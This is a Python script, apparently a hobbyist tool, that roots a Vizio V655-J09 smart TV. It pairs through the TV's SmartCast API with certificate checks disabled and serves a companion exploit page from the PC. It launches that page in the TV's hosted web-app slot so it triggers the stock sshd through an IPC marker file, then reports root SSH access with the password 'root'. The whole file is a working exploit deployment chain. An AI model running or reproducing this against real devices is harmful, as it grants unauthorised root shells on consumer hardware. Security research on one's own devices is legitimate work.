#!/usr/bin/env python3
"""Vizio V655-J09 root trigger - standalone deploy (no Kodi/media server needed).

What it does
  1. pairs with the TV (4-digit PIN shown on the TV) and saves the token
  2. serves root-app.html from this PC on the LAN
  3. launches the page in the TV's hosted web-app slot (NS 4 / APP ID 17)
  4. the page writes /tmp/sshd.up via the ApplicationController IPC
  5. the stock sshd service starts; log in with ssh root@<TV> (password root)

Usage
  python deploy.py --tv 192.168.1.17
  python deploy.py --tv <TV_IP> --port 8099 --pc-ip <PC_IP>

The PC must be on the same LAN as the TV and the Windows firewall must allow
inbound TCP on --port from the TV's address. Example (admin PowerShell):
  New-NetFirewallRule -DisplayName "Vizio root deploy (8099)" -Direction Inbound `
    -Protocol TCP -LocalPort 8099 -RemoteAddress 192.168.1.17 -Action Allow
"""
import argparse
import http.server
import json
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.request
import uuid
from pathlib import Path

HERE = Path(__file__).resolve().parent
PAGE = HERE / "root-app.html"
SESSION = HERE / "tv-session.json"


def make_opener():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.build_opener(
        urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx))


def api(tv, path, data=None, token=None, port=7345):
    body = json.dumps(data).encode() if data is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["AUTH"] = token
    req = urllib.request.Request("https://%s:%d%s" % (tv, port, path), body, headers,
                                 method="PUT" if data is not None else "GET")
    try:
        with make_opener().open(req, timeout=12) as r:
            raw = r.read(131072)
    except urllib.error.HTTPError as e:
        raw = e.read(4096)
    try:
        return json.loads(raw)
    except ValueError:
        return {"raw": raw.decode("utf-8", "replace")}


def load_session(tv):
    try:
        data = json.loads(SESSION.read_text(encoding="utf-8"))
        if data.get("tv") == tv and data.get("auth_token"):
            return data
    except Exception:
        pass
    return None


def pair(tv):
    device_id = "deploy-" + uuid.uuid4().hex[:16]
    device_name = "Vizio Root Deploy"
    r = api(tv, "/pairing/start", {"DEVICE_ID": device_id, "DEVICE_NAME": device_name})
    if r.get("STATUS", {}).get("RESULT") != "SUCCESS":
        raise RuntimeError("pairing/start failed: " + json.dumps(r)[:500])
    item = r.get("ITEM", {})
    pair_token = item.get("PAIRING_REQ_TOKEN")
    challenge = item.get("CHALLENGE_TYPE")
    print(">>> Look at the TV and enter the 4-digit PIN that appeared.", flush=True)
    pin = input("PIN: ").strip()
    r = api(tv, "/pairing/pair", {
        "DEVICE_ID": device_id, "CHALLENGE_TYPE": challenge,
        "RESPONSE_VALUE": pin, "PAIRING_REQ_TOKEN": pair_token})
    if r.get("STATUS", {}).get("RESULT") != "SUCCESS":
        raise RuntimeError("pairing/pair failed: " + json.dumps(r)[:500])
    token = r.get("ITEM", {}).get("AUTH_TOKEN")
    if not token:
        raise RuntimeError("pairing returned no token: " + json.dumps(r)[:500])
    SESSION.write_text(json.dumps({"tv": tv, "device_id": device_id,
                                   "auth_token": token}, indent=2), encoding="utf-8")
    print("Paired. Token saved to", SESSION)
    return token


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=str(HERE), **kwargs)

    def end_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        super().end_headers()

    def log_message(self, fmt, *args):
        pass


def start_server(port):
    srv = http.server.ThreadingHTTPServer(("0.0.0.0", port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def tcp_open(host, port, timeout=1.0):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except Exception:
        return False
    finally:
        s.close()


def main():
    ap = argparse.ArgumentParser(description="Vizio root trigger - standalone deploy")
    ap.add_argument("--tv", required=True, help="TV IP address, e.g. 192.168.1.17")
    ap.add_argument("--port", type=int, default=8099, help="HTTP port to serve root-app.html")
    ap.add_argument("--pc-ip", default=None, help="This PC's LAN IP (auto-detected if omitted)")
    ap.add_argument("--no-pair", action="store_true", help="never pair; use saved token only")
    args = ap.parse_args()

    if not PAGE.exists():
        sys.exit("missing page: %s" % PAGE)
    if not tcp_open(args.tv, 7345, 3):
        sys.exit("cannot reach %s:7345 (TV off? wrong network?)" % args.tv)

    pc_ip = args.pc_ip
    if not pc_ip:
        s = socket.socket()
        s.connect((args.tv, 7345))
        pc_ip = s.getsockname()[0]
        s.close()

    session = load_session(args.tv)
    if session is None:
        if args.no_pair:
            sys.exit("no saved token and --no-pair was given")
        token = pair(args.tv)
    else:
        token = session["auth_token"]

    url = "http://%s:%d/root-app.html" % (pc_ip, args.port)
    try:
        srv = start_server(args.port)
    except OSError as e:
        sys.exit("cannot listen on port %d: %s" % (args.port, e))

    print("Serving %s" % url)
    print("Launching the page in the TV's hosted web-app slot ...")
    launched = False
    for attempt in range(2):
        r = api(args.tv, "/app/launch",
                {"VALUE": {"NAME_SPACE": 4, "APP_ID": "17", "MESSAGE": url}}, token=token)
        result = r.get("STATUS", {}).get("RESULT")
        print("  /app/launch ->", result, json.dumps(r)[:300])
        if result == "SUCCESS":
            launched = True
            break
        if args.no_pair or attempt == 1:
            sys.exit("launch failed: " + json.dumps(r)[:500])
        print("  token rejected; pairing again ...")
        token = pair(args.tv)
    if not launched:
        sys.exit("TV did not accept the launch")

    print("Waiting for the TV page to run and for sshd to start (port 22) ...")
    ok = False
    for _ in range(40):
        if tcp_open(args.tv, 22, 1):
            ok = True
            break
        time.sleep(1)

    if ok:
        print("\nSUCCESS: sshd is up on %s." % args.tv)
        print("  ssh root@%s   (password: root)" % args.tv)
        print("  verify:  id   and   sed -n '/^Uid:/p;/^Gid:/p' /proc/self/status")
        print("  then:    touch /tmp/sshd.up   # sshd reads the marker; already created by the page")
    else:
        print("\nPort 22 did not open. The page may not have run; check the TV screen.")
        print("  - is the TV on the SmartCast input and showing 'Vizio root trigger'?")
        print("  - can the TV reach %s? (PC firewall must allow inbound TCP %d from the TV)" % (url, args.port))
        print("      admin PowerShell: New-NetFirewallRule -DisplayName 'Vizio root deploy (%d)' "
              "-Direction Inbound -Protocol TCP -LocalPort %d -RemoteAddress %s -Action Allow"
              % (args.port, args.port, args.tv))
        print("  - is the TV running a hosted web app? (app 17)")
    print("\nServing while this window stays open. Press Ctrl+C to stop.")
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        srv.shutdown()


if __name__ == "__main__":
    main()
